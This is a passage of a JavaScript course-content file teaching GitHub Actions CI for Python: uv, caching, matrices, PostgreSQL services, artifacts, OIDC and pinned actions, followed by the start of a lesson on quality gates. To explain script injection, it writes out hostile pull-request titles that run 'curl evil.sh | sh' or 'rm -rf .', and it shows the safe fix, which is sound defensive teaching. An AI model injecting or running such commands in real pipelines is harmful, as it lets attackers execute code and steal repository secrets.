import { lesson } from '../mk.js';

export default {
/* == github-actions-python == */
'github-actions-python': lesson({
  min: 36,
  learn: ["Read and write a workflow for a Python project","Test on several Python versions with a matrix","Use uv and its cache correctly in a pipeline","Test against a real PostgreSQL","Build once and hand the result on","Protect secrets from foreign pull requests"],
  met: ["Input", "Operation", "Result"],
  boxes: [["repo","Repository","doc","push, pull request"],["run","Runner","server","a fresh machine"],["cache","Cache","layers","saves minutes"],["sec","Secrets","lock","tokens, rights"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "One laptop", h: "Who can deploy when Kim is on holiday?", 
      p: ["The bike rental company has a small image, a cluster and good numbers. But the image is built on Kim's laptop, with a script that nobody else has, and forty times a week. In August Kim is in the mountains without a network. A bug in the prices must be repaired. A colleague builds the image, with Python 3.12 instead of 3.14, with a changed file that was never committed, and without having run the tests. The repair works, the login no longer does.",
          "**Continuous integration**, CI for short, means: every change is built and tested on a fresh machine, by the same description, before it comes to the others. This description lies in the repository beside the code. So it is versioned and checked like code, and nobody has to remember anything. The course uses GitHub Actions; with GitLab the words are different but the ideas are the same. In this module you build the way from a push to production, piece by piece."],
      c: ["key","A fresh machine, a description in the repository, on every change. No laptop is part of production."], on: ["run"], o: {"mem":{"l":"One laptop","c":["image from a laptop","another Python, a file that was never committed","nobody can build it again"],"hl":[2]}},
      f: [["run","mem","good","another Python, a file that was never committed"]], note: ".github/workflows/ci.yml", m: ["image from a laptop","another Python, a file that was never committed","nobody can build it again"], hub: [["java","ci-pipelines"],["docker","ci-cd-docker"]] },
    { tag: "CONCEPT", n: "Four words", h: "What does a pipeline consist of?", 
      p: ["A **workflow** is a YAML file in `.github/workflows/`. It starts with an event, such as a push. It consists of **jobs**, which run at the same time unless one says `needs: test`. Each job gets a machine of its own, the **runner**, fresh and empty, which is thrown away afterwards. A job consists of **steps**, one after the other: either `run:` with a command, or `uses:` with a finished building block, an *action*. If a step ends with another exit code than 0, the job is red and the rest is left out.",
          "Two consequences surprise beginners. Jobs share **nothing**: what one has installed or built, the next one does not have, unless you hand it on as an artifact. And your repository is not there at the beginning, so `actions/checkout` is almost always the first step. It fetches only the last commit; if you derive the version from tags, as with `setuptools-scm`, you need `fetch-depth: 0`, or the version is suddenly 0.1.dev1."],
      c: ["key","Event → workflow → jobs side by side → steps one after another. Each job is a fresh machine."], on: ["repo"], o: {"mem":{"l":"Four words","c":["job \"build\" makes dist/, job \"publish\" needs it","another machine","the folder is empty without an artifact"],"hl":[2]}},
      f: [["repo","mem","good","another machine"]], note: "jobs: {test: {runs-on: ubuntu-latest, steps: [{uses: actions/checkout@v6}, {run: uv run pytest}]}}", m: ["job \"build\" makes dist/, job \"publish\" needs it","another machine","the folder is empty without an artifact"] },
    { tag: "CONCEPT", n: "When it runs", h: "On which events do you start?", 
      p: ["Two are enough at the beginning. `pull_request` checks a proposal, and in fact the *merged* result of your branch and main. `push` to `main` checks what is really there, and then builds and deploys. If you write only `on: push`, every commit in a pull request from the same repository is fine, but proposals from outside are not checked; if you write both without a filter, everything runs twice. `schedule` helps with things that break without a change of yours: a new version of a library, an expired certificate.",
          "If you push three times in five minutes, three runs work, and only the last one interests you. `concurrency` with the name of the branch and `cancel-in-progress: true` ends the older ones. **Not** for deployments: an update that is cut off in the middle leaves half a state. There you want them one after the other, so `cancel-in-progress: false`. And always set `timeout-minutes`, for by default a job that hangs runs for six hours."],
      c: ["key","pull_request + push to main. Cancel old runs when testing, never when deploying. Always a time limit."], on: ["repo"], o: {"mem":{"l":"When it runs","c":["3 pushes in 5 minutes, 8 minutes per run","without concurrency 24 minutes","with it about 13"],"hl":[2]}},
      f: [["repo","mem","good","without concurrency 24 minutes"]], note: "concurrency: {group: \"ci-${{ github.ref }}\", cancel-in-progress: true}", m: ["3 pushes in 5 minutes, 8 minutes per run","without concurrency 24 minutes","with it about 13"] },
    { tag: "SOLUTION", n: "With uv", h: "How do you install Python and packages?", 
      p: ["Two lines: the action `astral-sh/setup-uv`, and `uv sync --locked`. uv fetches the Python version from `.python-version`, creates `.venv`, and installs exactly what is in `uv.lock`. The word **`--locked`** matters: if somebody has changed `pyproject.toml` but not the lock file, the step fails, instead of quietly calculating a new one. `--frozen` would not even look. Then `uv run pytest` runs in this environment, without any *activate*.",
          "With pip the same is `actions/setup-python` and `pip install --require-hashes -r requirements.txt`. What you should not do is `pip install -r requirements.txt` with open versions, such as `fastapi>=0.100`. Then today's run tests something else than yesterday's, and a red pipeline has nothing to do with your change. Test the *newest* versions deliberately, once a week in a run of its own: `uv lock --upgrade`, then the tests. If it becomes red you know it before your customers do."],
      c: ["key","uv sync --locked: exactly the lock file, or an error. New versions only in a run of their own."], on: ["run"], o: {"mem":{"l":"With uv","c":["pyproject.toml changed, uv.lock not","uv sync --locked","an error in 1 second instead of a surprise later"],"hl":[2]}},
      f: [["run","mem","good","uv sync --locked"]], note: "- run: uv sync --locked   - run: uv run pytest", m: ["pyproject.toml changed, uv.lock not","uv sync --locked","an error in 1 second instead of a surprise later"] },
    { tag: "THEORY", n: "The cache", h: "Why is the second run faster?", 
      p: ["A fresh machine must load all packages again. A cache keeps a folder between runs, under a **key**. If the key exists, the folder is unpacked; if not, the job works without it and stores it at the end. A cache entry is never changed. So the key must contain everything that the content depends on: operating system, Python version, and the hash of `uv.lock`. If the lock file changes, there is a new key and a new entry. `setup-uv` does this with `enable-cache: true`.",
          "`restore-keys` help with a miss: a beginning of the key for which the newest matching entry is taken. Then 78 of 80 packages are there, and only two are loaded. Cache the downloads of uv, not `.venv`: that contains absolute paths and the exact Python. A branch may read the entries of `main` but not those of other branches, a protection against poisoned ones. And a cache is only ever a help: the run must be right without it, only slower."],
      c: ["key","Key = system + Python + hash of the lock file. Entries never change. Without the cache it must work too."], on: ["cache"], o: {"mem":{"l":"The cache","c":["key only \"uv-linux\"","the first entry stays forever","new packages are loaded again on every run"],"hl":[2]}},
      f: [["cache","mem","good","the first entry stays forever"]], note: "key: uv-${{ runner.os }}-3.14-${{ hashFiles('uv.lock') }}", m: ["key only \"uv-linux\"","the first entry stays forever","new packages are loaded again on every run"] },
    { tag: "CONCEPT", n: "The matrix", h: "How do you test on five versions at once?", 
      p: ["A library that promises Python 3.11 to 3.15 has to be tested on all of them. `strategy.matrix` makes one job from every combination of the lists: five versions × two operating systems = ten jobs, all at the same time. With `include` you add single ones, for example the oldest permitted dependencies, `uv sync --resolution lowest-direct`, and with `exclude` you take some out. `fail-fast` is on by default: the first red one cancels all others. With a library switch it off, since you want to know *where* it fails.",
          "Do not multiply without a thought. 5 × 3 × 4 are sixty jobs, and most of them never find anything that others do not. Test all versions on Linux, and Windows and macOS only with the oldest and the newest. A **service** that you run yourself needs no matrix: it runs on exactly one Python, the one in the image. There a second job with the *next* version is useful, with `continue-on-error: true`, so that you learn early what will break."],
      c: ["key","Library: matrix over all promised versions. Service: exactly the version of the image, plus a look ahead."], on: ["run"], o: {"mem":{"l":"The matrix","c":["5 versions × 3 systems = 15 jobs","all on Linux, the ends on the others","9 jobs, nearly the same insight"],"hl":[2]}},
      f: [["run","mem","good","all on Linux, the ends on the others"]], note: "strategy: {fail-fast: false, matrix: {python: [\"3.11\", \"3.12\", \"3.13\", \"3.14\", \"3.15\"]}}", m: ["5 versions × 3 systems = 15 jobs","all on Linux, the ends on the others","9 jobs, nearly the same insight"] },
    { tag: "CONCEPT", n: "A real database", h: "Where does PostgreSQL come from in the pipeline?", 
      p: ["SQLite in tests and PostgreSQL in production behave differently: `ON CONFLICT`, JSON, locks, sorting. `services:` starts containers beside the job, for example `postgres:18`, and they are thrown away at the end. The job reaches them at `localhost` if the port is published. Without a health check your tests begin while the database is still starting, and fail one time in ten. `--health-cmd pg_isready` in the options makes the runner wait.",
          "Speed comes from settings that you would never use in production: `fsync=off`, data in memory. Each test runs in a transaction that is rolled back at the end, as you know it from the module on testing. **testcontainers** is the alternative: there a fixture starts the container, and it is the same on the laptop and in the pipeline. That is the better solution if you often run tests at home, and `services` the simpler one if there is only one database."],
      c: ["key","The same database as in production, with a health check. testcontainers if it shall be the same at home."], on: ["run"], o: {"mem":{"l":"A real database","c":["no health check","the tests start 2 s before the database","\"connection refused\", now and then"],"hl":[2]}},
      f: [["run","mem","good","the tests start 2 s before the database"]], note: "options: --health-cmd pg_isready --health-interval 2s --health-retries 15", m: ["no health check","the tests start 2 s before the database","\"connection refused\", now and then"] },
    { tag: "PROBLEM", n: "Slow and shaky", h: "What do you do about twelve minutes and red runs without a reason?", 
      p: ["If a run takes twelve minutes, people start something else, and gather changes. So measure first: `pytest --durations=10` shows the slowest tests, and mostly three of them wait with `sleep`. Then spread: `pytest -n auto` with xdist uses all cores of the machine. If that is not enough, several machines share the tests, for example four jobs with `pytest-split`. Checks that take seconds, Ruff and types, get a job of their own, so that the answer to a forgotten import comes after 20 seconds.",
          "Worse than slow is **shaky**: a test that is red one time in fifty. With 40 such runs a day somebody sees an unfounded red every day, presses *Re-run*, and soon also when it is a real one. Repeating automatically hides it. Better: mark it, take it out of the way within a day, write a ticket, repair it. The causes are nearly always the same: the clock, the order of tests, a shared port, the network, or a `sleep` that is too short."],
      c: ["warn","A test that is sometimes red teaches the team to ignore red. Repair it or remove it."], bad: ["run"], o: {"mem":{"l":"Slow and shaky","c":["30 shaky tests, each red in 1 of 1000 runs","1 − 0.999³⁰","3 % of all runs are red without a reason"],"hl":[2]}},
      f: [["run","mem","bad","1 − 0.999³⁰"]], note: "pytest -n auto --durations=10", m: ["30 shaky tests, each red in 1 of 1000 runs","1 − 0.999³⁰","3 % of all runs are red without a reason"] },
    { tag: "CONCEPT", n: "Artifacts", h: "How does the result get to the next job?", 
      p: ["A job stores files with `upload-artifact`, another fetches them with `download-artifact`. Typical are the finished wheel, the coverage report, and pictures from failed browser tests; for these `if: failure()` or `if: always()`, since steps after a red one are left out otherwise. A cache may be missing at any time, an artifact is a result that you rely on. It is kept for 90 days by default, so set `retention-days: 7` for the large ones.",
          "The most important rule of the whole module: **build once**. The wheel or the image which was tested is the one that goes to production, not a second one built from the same commit. Otherwise a new base image may have come between the two. For images the artifact is the registry: build, push with the commit as its tag, and hand on the **digest** `sha256:…` as an `output` of the job. Test, staging and production take exactly this one."],
      c: ["key","Artifact = result that is needed, cache = help. Build once, then hand on the digest."], on: ["cache"], o: {"mem":{"l":"Artifacts","c":["tests with image A, deployment builds image B","the base image has changed in between","nobody has tested B"],"hl":[2]}},
      f: [["cache","mem","good","the base image has changed in between"]], note: "outputs: {digest: \"${{ steps.push.outputs.digest }}\"}", m: ["tests with image A, deployment builds image B","the base image has changed in between","nobody has tested B"] },
    { tag: "PROBLEM", n: "Foreign code", h: "What can a pull request do to you?", 
      p: ["In a public project anybody can send a pull request, and your pipeline **runs their code**: `conftest.py`, a build script, a test. So with `pull_request` from a fork there are no secrets and only reading rights. The dangerous brother is `pull_request_target`: it runs with your secrets, and is meant for labels and comments. Whoever checks out and runs the foreign code in it gives away everything. In this way several well-known packages were taken over.",
          "The second gap is in the YAML. `run: echo \"${{ github.event.pull_request.title }}\"` inserts the text *before* the shell sees it. A title such as `\"; curl evil.sh | sh; \"` is then a command. Give foreign text to the step as an environment variable and write `\"$TITLE\"`. And reduce the token that each job gets: `permissions: {contents: read}` at the top, and more only in the job that needs it. The tool **zizmor** finds such places in your workflows."],
      c: ["warn","Never run foreign code together with secrets. Never put foreign text into `run:` with ${{ }}."], bad: ["sec"], o: {"mem":{"l":"Foreign code","c":["title: \"; rm -rf . ;\"","run: echo \"${{ …title }}\"","the shell executes it"],"hl":[2]}},
      f: [["sec","mem","bad","run: echo \"${{ …title }}\""]], note: "env: {TITLE: \"${{ github.event.pull_request.title }}\"}   run: echo \"$TITLE\"", m: ["title: \"; rm -rf . ;\"","run: echo \"${{ …title }}\"","the shell executes it"] },
    { tag: "SOLUTION", n: "Fewer secrets", h: "How do you upload without a password?", 
      p: ["The best secret is one that does not exist. With **OpenID Connect** GitHub gives the job a short-lived certificate: \"I am the workflow release.yml in the repository rides, on the branch main\". AWS, Google Cloud, Azure or PyPI check it and hand out a token for some minutes. At PyPI this is called *trusted publishing*. The job needs `permissions: {id-token: write}`, and no key lies around which could be stolen or forgotten. Together with an `environment` that needs an approval, nobody uploads by accident.",
          "Then there are the actions of others. `uses: someone/action@v3` is a movable name: whoever takes over that account can put other code behind it, and it runs with your token. This happened in 2025 to an action used by 23,000 projects. The remedy was to write the full commit instead of the tag. Since October 2026 GitHub has **lock files for workflows**: `.github/workflows/actions.lock`, made by an extension of `gh`, fixes the commits of all actions, the indirect ones too. It is `uv.lock` for your pipeline."],
      c: ["key","OIDC instead of stored keys. Actions fixed by lock file or commit. Rights as small as possible."], on: ["sec"], o: {"mem":{"l":"Fewer secrets","c":["AWS_SECRET_KEY stored for four years","OIDC: a token for 15 minutes","nothing left to steal"],"hl":[2]}},
      f: [["sec","mem","good","OIDC: a token for 15 minutes"]], note: "permissions: {id-token: write, contents: read}", m: ["AWS_SECRET_KEY stored for four years","OIDC: a token for 15 minutes","nothing left to steal"] },
    { tag: "TRADE-OFF", n: "YAML or Python?", h: "How much belongs into the workflow?", 
      p: ["The longer the YAML, the worse: you cannot start it on your laptop, there are no tests, and every try costs a push and five minutes. So keep it thin. What the pipeline does stands in commands which work at home as well: `uv run nox -s tests`, `just check`, or a small Python script in `scripts/`. The workflow only says when, where and with which rights. Then a change of the provider is a matter of an afternoon, and a red run can be repeated on your own machine.",
          "Watch the costs as well. For public projects the runners are free, for private ones there is a number of free minutes, then it costs; Windows counts double and macOS ten times. A runner of your own is faster and cheaper with many runs, but never for public repositories, because foreign code would run in your network. And think about people: ten minutes of waiting, forty times a week, are most of a working day."],
      c: ["key","Thin YAML, logic in scripts that also run at home. Own runners never for public projects."], on: ["repo"], o: {"mem":{"l":"YAML or Python?","c":["200 lines of bash in the YAML","every try: push, wait for 5 minutes","a script: 5 seconds at home"],"hl":[2]}},
      f: [["repo","mem","good","every try: push, wait for 5 minutes"]], note: "- run: uv run python scripts/release.py --check", m: ["200 lines of bash in the YAML","every try: push, wait for 5 minutes","a script: 5 seconds at home"] },
    { tag: "RECAP", n: "The way so far", h: "What do you take along?", 
      p: ["A push starts a workflow on a fresh machine. `uv sync --locked` installs exactly the lock file, the cache makes it quick, a matrix tests what you promise, and a real PostgreSQL stands beside it. Old runs are cancelled, hanging ones are ended. What is built is built once and handed on by its digest. Foreign code never sees secrets, the token can do little, and instead of stored keys there are certificates for minutes. The YAML stays thin.",
          "At the bike rental company the first workflow had 40 lines and needed one afternoon. A run takes four minutes. Kim can go to the mountains, for whoever may merge can deploy as well. After two weeks, though, something new appears: all runs are green, and still the price of a ride was wrong on Tuesday. The tests did not check it, a type error slept in a rare branch, and a package with a known hole had been in there since spring. Green means only what you check. What that should be is the next lesson."],
      c: ["key","Fresh machine, lock file, real database, build once, few rights."], on: ["repo"], o: {"mem":{"l":"The way so far","c":["push → 4 minutes → tested image with a digest","without any laptop","everybody can do it"],"hl":[2]}},
      f: [["repo","mem","good","without any laptop"]], note: "next: quality gates", m: ["push → 4 minutes → tested image with a digest","without any laptop","everybody can do it"] },
  ],
  code: { title: 'PYTHON', name: "matrix.py", src: `from itertools import product

def expand(matrix):
    """strategy.matrix of GitHub: all combinations, minus exclude, then include."""
    include, exclude = matrix.get("include", []), matrix.get("exclude", [])
    axes = {k: v for k, v in matrix.items() if k not in ("include", "exclude")}
    jobs = [dict(zip(axes, values)) for values in product(*axes.values())] if axes else []
    jobs = [j for j in jobs if not any(e.items() <= j.items() for e in exclude)]
    original = [dict(j) for j in jobs]
    for extra in include:
        fits = [j for j, o in zip(jobs, original) if all(o.get(k, v) == v for k, v in extra.items() if k in axes)]
        if fits and set(extra) & set(axes) != set(extra): [j.update(extra) for j in fits]      # adds something to existing jobs
        else: jobs.append(dict(extra))                                                          # a job of its own
    return jobs

versions = ["3.11", "3.12", "3.13", "3.14", "3.15"]
print("all:    ", len(expand({"python": versions, "os": ["linux", "windows", "macos"]})), "jobs")
thin = {"python": versions, "os": ["linux"],
        "include": [{"python": p, "os": s} for s in ("windows", "macos") for p in ("3.11", "3.15")] + [{"python": "3.11", "os": "linux", "resolution": "lowest-direct"}]}
jobs = expand(thin)
print("chosen: ", len(jobs), "jobs")
for job in jobs: print("  ", " · ".join(job.values()))

print("\\nmisleading red with 30 shaky tests, each 1 in 1000:", f"{1 - 0.999 ** 30:.1%} of the runs,", f"{40 * (1 - 0.999 ** 30):.1f} per day at 40 runs")`, out: `all:     15 jobs
chosen:  9 jobs
   3.11 · linux · lowest-direct
   3.12 · linux
   3.13 · linux
   3.14 · linux
   3.15 · linux
   3.11 · windows
   3.15 · windows
   3.11 · macos
   3.15 · macos

misleading red with 30 shaky tests, each 1 in 1000: 3.0% of the runs, 1.2 per day at 40 runs
` },
  codes: [{ title: 'PYTHON', name: "cache.py", src: `from hashlib import sha256

class Cache:
    """Entries never change. Exact key, otherwise the newest entry that begins with a restore key."""
    def __init__(self): self.entries = {}
    def restore(self, key, *prefixes):
        for wanted in (key, *prefixes):
            for name in reversed(self.entries):
                if name == wanted or (wanted != key and name.startswith(wanted)): return name, self.entries[name]
        return None, set()
    def save(self, key, content):
        if key in self.entries: return False
        self.entries[key] = set(content); return True

def ci(cache, lock, good_key):
    digest = sha256(repr(sorted(lock)).encode()).hexdigest()[:6]
    key = f"uv-linux-3.14-{digest}" if good_key else "uv-linux"
    hit, have = cache.restore(key, "uv-linux-3.14-") if good_key else cache.restore(key)
    missing = lock - have
    cache.save(key, lock)
    kind = "hit" if hit == key else "similar" if hit else "miss"
    return f"{kind:8} {len(missing):3} packages to load, {8 + len(missing) * 0.6:4.0f} s"

base = {f"package-{n}==1.0" for n in range(80)}
updated = base - {"package-3==1.0"} | {"package-3==1.1", "httpx==0.28"}
for good in (True, False):
    print("key with the hash of uv.lock" if good else "\\nkey without a hash")
    cache = Cache()
    for text, lock in [("first run", base), ("again", base), ("two packages new", updated), ("again", updated), ("again", updated)]:
        print(f"  {text:18}", ci(cache, lock, good))`, out: `key with the hash of uv.lock
  first run          miss      80 packages to load,   56 s
  again              hit        0 packages to load,    8 s
  two packages new   similar    2 packages to load,    9 s
  again              hit        0 packages to load,    8 s
  again              hit        0 packages to load,    8 s

key without a hash
  first run          miss      80 packages to load,   56 s
  again              hit        0 packages to load,    8 s
  two packages new   hit        2 packages to load,    9 s
  again              hit        2 packages to load,    9 s
  again              hit        2 packages to load,    9 s
` }, { title: 'PYTHON', name: "pipeline.py", src: `def schedule(jobs):
    """Jobs run side by side as soon as all their needs are green. jobs: name → (minutes, needs, green)."""
    end, state = {}, {}
    while len(state) < len(jobs):
        for name, (minutes, needs, green) in jobs.items():
            if name in state or not all(n in state for n in needs): continue
            if any(state[n] != "green" for n in needs): state[name], end[name] = "left out", max(end[n] for n in needs); continue
            end[name] = max((end[n] for n in needs), default=0) + minutes
            state[name] = "green" if green else "red"
    return state, end

def show(title, jobs):
    state, end = schedule(jobs)
    print(f"{title}: answer after {max(end.values()):.1f} min, {sum(m for n, (m, _, _) in jobs.items() if state[n] != 'left out'):.1f} min of machines")
    print("  ", ", ".join(f"{n} {state[n]} ({end[n]:.1f})" for n in jobs))

show("everything in one job       ", {"all": (0.3 + 0.6 + 8 + 1.5 + 0.5, [], True)})
good = {"lint": (0.3, [], True), "types": (0.6, [], True), **{f"tests-{i}": (2.4, [], True) for i in range(4)}}
good |= {"build": (1.5, ["lint", "types"], True)}
good |= {"deploy": (0.5, [*[f"tests-{i}" for i in range(4)], "build"], True)}
show("divided                     ", good)
show("divided, a forgotten import ", good | {"lint": (0.3, [], False)})

def runs(pushes, minutes, cancel):
    """How long do the machines work if you push several times in a row?"""
    return sum(min(minutes, nxt - at) if cancel and nxt is not None else minutes for at, nxt in zip(pushes, [*pushes[1:], None]))
print("\\n3 pushes at 0, 2 and 5 min, 8 min each:", runs([0, 2, 5], 8, False), "min, with cancel-in-progress", runs([0, 2, 5], 8, True), "min")`, out: `everything in one job       : answer after 10.9 min, 10.9 min of machines
   all green (10.9)
divided                     : answer after 2.9 min, 12.5 min of machines
   lint green (0.3), types green (0.6), tests-0 green (2.4), tests-1 green (2.4), tests-2 green (2.4), tests-3 green (2.4), build green (2.1), deploy green (2.9)
divided, a forgotten import : answer after 2.4 min, 10.5 min of machines
   lint red (0.3), types green (0.6), tests-0 green (2.4), tests-1 green (2.4), tests-2 green (2.4), tests-3 green (2.4), build left out (0.6), deploy left out (2.4)

3 pushes at 0, 2 and 5 min, 8 min each: 24 min, with cancel-in-progress 13 min
` }, { title: 'PYTHON', name: "ci.yml", norun: true, src: `name: ci
on:
  pull_request:
  push: {branches: [main]}
permissions: {contents: read}                                      # everything else only where it is needed
concurrency: {group: "ci-\${{ github.ref }}", cancel-in-progress: "\${{ github.event_name == 'pull_request' }}"}

jobs:
  quick:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - uses: actions/checkout@v6
        with: {persist-credentials: false}
      - uses: astral-sh/setup-uv@v8.0.0
        with: {enable-cache: true}
      - run: uv sync --locked
      - run: uv run ruff check . && uv run ruff format --check . && uv run mypy src

  tests:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    services:
      postgres:
        image: postgres:18
        env: {POSTGRES_PASSWORD: test}                              # only for this throwaway database
        ports: ["5432:5432"]
        options: --health-cmd pg_isready --health-interval 2s --health-retries 15
    steps:
      - uses: actions/checkout@v6
      - uses: astral-sh/setup-uv@v8.0.0
        with: {enable-cache: true}
      - run: uv sync --locked
      - run: uv run pytest -n auto --durations=10
        env: {DATABASE_URL: "postgresql://postgres:test@localhost/postgres"}

  image:
    needs: [quick, tests]
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    permissions: {contents: read, id-token: write}                  # OIDC instead of a stored password
    outputs: {digest: "\${{ steps.push.outputs.digest }}"}           # build once, hand on the digest
    steps:
      - uses: actions/checkout@v6
      # sign in to the registry with the OIDC token here
      - id: push
        uses: docker/build-push-action@v6
        with: {push: true, tags: "registry.example.com/rides:\${{ github.sha }}", cache-from: "type=gha", cache-to: "type=gha,mode=max"}
# The numbers after @ are those of the time of writing. setup-uv has no moving v8, on purpose.
# Fix all of them with a lock file (actions.lock) or with full commits.` }],
  quiz: [["Which command makes the pipeline fail when `uv.lock` does not match `pyproject.toml`?",["uv sync","uv sync --locked","uv sync --frozen"],1,"--frozen does not compare, and without an option the lock file is renewed."],["What belongs into the key of the package cache?",["The number of the run","The name of the author","System, Python version and hash of the lock file"],2,"Everything that the content depends on, and nothing else."],["Why not `run: echo \"${{ github.event.pull_request.title }}\"`?",["The title is inserted before the shell runs, so it can be a command","Titles are too long","echo does not exist on Windows"],0,"Hand it over as an environment variable."]],
  cheat: ["Event → workflow → jobs (side by side, fresh machine each) → steps. `needs:` makes an order.","`on: pull_request` + `push: {branches: [main]}`; `concurrency` with cancel for tests, never for deployments; `timeout-minutes`.","`setup-uv` with `enable-cache: true`, then `uv sync --locked`, `uv run pytest -n auto`.","Cache key: system, Python, `hashFiles('uv.lock')`. The run must be right without the cache.","Matrix: `fail-fast: false` for libraries. A service needs only the version of its image.","`services: postgres` with `--health-cmd pg_isready`.","Artifact for results, digest for images: build once, test and deploy the same thing.","`permissions: {contents: read}`, OIDC instead of keys, actions fixed by lock file, foreign text only through `env`."],
}),
/* == end github-actions-python == */
/* == quality-gates-python == */
'quality-gates-python': lesson({
  min: 36,
  learn: ["Arrange checks by speed and place","Set up Ruff for formatting and linting","Use a type checker as a gate","Read coverage correctly and test your tests","Look for secrets and known holes","Introduce gates into old code without a standstill"],
  met: ["Input", "Operation", "Result"],
  boxes: [["code","The change","doc","what you wrote"],["fast","Fast gates","bell","format, lint, types"],["test","Tests","search","do they notice?"],["safe","Security","shield","secrets, packages"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Everything green", h: "Why did three bugs get through?", 
      p: ["The new pipeline of the bike rental company is green, forty times a week. On Tuesday a customer notices that a ride of 31 minutes costs exactly as much as one of 30. On Wednesday there is a `TypeError: unsupported operand … 'NoneType' and 'int'`, in a branch that runs only when a station has just been removed. On Thursday the security team writes that a package with a hole has been in the image since March. All three were in the code when the pipeline said green.",
          "A pipeline finds only what you make it look for. Such a check, which has to be passed before a change goes on, is called a **quality gate**. There are cheap ones that take a tenth of a second and find surprisingly much, and expensive ones for the rest. This lesson puts them in order, sets them up, and says honestly what each one *does not* find. And it answers the question of how to begin when there is old code with four hundred findings."],
      c: ["key","Green means only: what is checked is in order. Each gate finds its own kind of bug."], on: ["code"], o: {"mem":{"l":"Everything green","c":["31 minutes cost as much as 30","tests green, for nobody tests the limit","a customer finds it"],"hl":[2]}},
      f: [["code","mem","good","tests green, for nobody tests the limit"]], note: "format → lint → types → tests → security", m: ["31 minutes cost as much as 30","tests green, for nobody tests the limit","a customer finds it"] },
    { tag: "CONCEPT", n: "The order", h: "Where does which check belong?", 
      p: ["The earlier a bug is found, the cheaper it is. In the **editor** the linter and the type checker report while you type. At the **commit** a hook looks at the changed files, two seconds at most. In the **pull request** everything runs on a clean machine, a few minutes. At **night** there is time for what is slow. The same tools with the same settings run in all places, and these stand in `pyproject.toml`, not in the settings of an editor.",
          "Only one place is **binding**: the pipeline. Editor and hook are a help for you, they can be switched off or missing. In the repository you say with *branch protection* which jobs must be green before a merge is possible, for everybody, the team lead included. Order them so that the quick ones answer first, but let them run side by side: whoever has forgotten an import wants to know after 20 seconds, and not only then learn that three tests are red as well."],
      c: ["key","As early as possible for you, binding in the pipeline. One set of settings for all places."], on: ["fast"], o: {"mem":{"l":"The order","c":["a forgotten import","in the editor 0.1 s, in the pipeline 40 s, with the customer 3 days","the same bug"],"hl":[2]}},
      f: [["fast","mem","good","in the editor 0.1 s, in the pipeline 40 s, with the customer 3 days"]], note: "[tool.ruff]  [tool.mypy]  [tool.pytest]  → all in pyproject.toml", m: ["a forgotten import","in the editor 0.1 s, in the pipeline 40 s, with the customer 3 days","the same bug"] },
    { tag: "CONCEPT", n: "Format", h: "Why should nobody discuss blanks?", 
      p: ["A formatter writes your code in one fixed form: quotation marks, line breaks, blanks. `ruff format` does this for a hundred thousand lines in less than a second, almost exactly like Black. There are hardly any settings, on purpose. The gain is not that this form is the most beautiful. It is that nobody talks about it any more: reviews deal with the content, and a diff shows only what has really changed.",
          "In the pipeline use `ruff format --check`, which changes nothing and only ends with 1. A robot that corrects and commits by itself sounds comfortable, but starts new runs and gets in the way of your next push. Formatting an old project for the first time is one single large commit without any other change. Write its number into `.git-blame-ignore-revs`, then `git blame` goes on showing who really wrote a line. GitHub reads this file by itself."],
      c: ["key","One form, decided by a tool. --check in the pipeline, the large change in a commit of its own."], on: ["fast"], o: {"mem":{"l":"Format","c":["14 review comments on blanks","ruff format","0, and somebody has found the bug"],"hl":[2]}},
      f: [["fast","mem","good","ruff format"]], note: "uv run ruff format .        # in the pipeline: ruff format --check .", m: ["14 review comments on blanks","ruff format","0, and somebody has found the bug"] },
    { tag: "THEORY", n: "The linter", h: "What does it find without running anything?", 
      p: ["Ruff reads the program as a syntax tree, as you know it from the module on the inside of Python, and looks for patterns. Rules have letters: `F` for real errors such as unknown names, `E` and `W` for style, `I` for the order of imports, `B` for traps such as mutable defaults, `UP` for old spellings, `S` for security, `ASYNC` for blocking calls in async functions, `DTZ` for times without a zone. More than 800 exist, and by default only a few are on.",
          "Begin with `F, E, I, B, UP` and add a group when a bug has occurred that it would have found. `ALL` is a mistake, because rules contradict each other, and each new version brings new ones. `ruff check --fix` repairs what is safe. For an exception write the rule and the reason: `# noqa: S603 - fixed command, no user input`. A bare `# noqa` hides everything, future bugs included; `RUF100` reports exceptions which are no longer needed."],
      c: ["key","Patterns in the syntax tree. Start small: F, E, I, B, UP. Exceptions with a rule and a reason."], on: ["fast"], o: {"mem":{"l":"The linter","c":["def add(ride, rides=[])","B006","a list that all calls share, found in 0.1 s"],"hl":[2]}},
      f: [["fast","mem","good","B006"]], note: "[tool.ruff.lint]  select = [\"F\", \"E\", \"I\", \"B\", \"UP\", \"S\", \"ASYNC\", \"DTZ\"]", m: ["def add(ride, rides=[])","B006","a list that all calls share, found in 0.1 s"] },
    { tag: "CONCEPT", n: "Types", h: "What does a type checker see that tests do not?", 
      p: ["Tests check the cases you thought of. A type checker looks at **all** paths: `find()` returns `Ride | None`, and in line 40 somebody uses `.price` without asking. This was the bug on Wednesday. mypy is the oldest and the reference, **pyright** is quick and drives VS Code, and **ty** by the makers of Ruff as well as **Pyrefly** by Meta are new and much quicker, but do not yet see everything the same way. Choose *one* as the gate, since they contradict each other in details.",
          "Strict is worthwhile, but not in one day. Begin with new modules: `strict = true` in general, and for old packages an exception, which becomes shorter from month to month. Two leaks to watch: `Any` spreads silently, for instance from a library without types or from `json.loads`, and switches the check off for all that comes after. And `# type: ignore` always with a code, `# type: ignore[arg-type]`; with `warn_unused_ignores` superfluous ones are reported."],
      c: ["key","The type checker walks through all paths, also the rare ones. One checker as the gate, strict by module."], on: ["fast"], o: {"mem":{"l":"Types","c":["find(812).price, find returns Ride or None","tests green","mypy: Item \"None\" has no attribute \"price\""],"hl":[2]}},
      f: [["fast","mem","good","tests green"]], note: "[tool.mypy]  strict = true   ·   [[tool.mypy.overrides]]  module = \"rides.legacy.*\"", m: ["find(812).price, find returns Ride or None","tests green","mypy: Item \"None\" has no attribute \"price\""] },
    { tag: "PROBLEM", n: "100 percent", h: "What does coverage tell you?", 
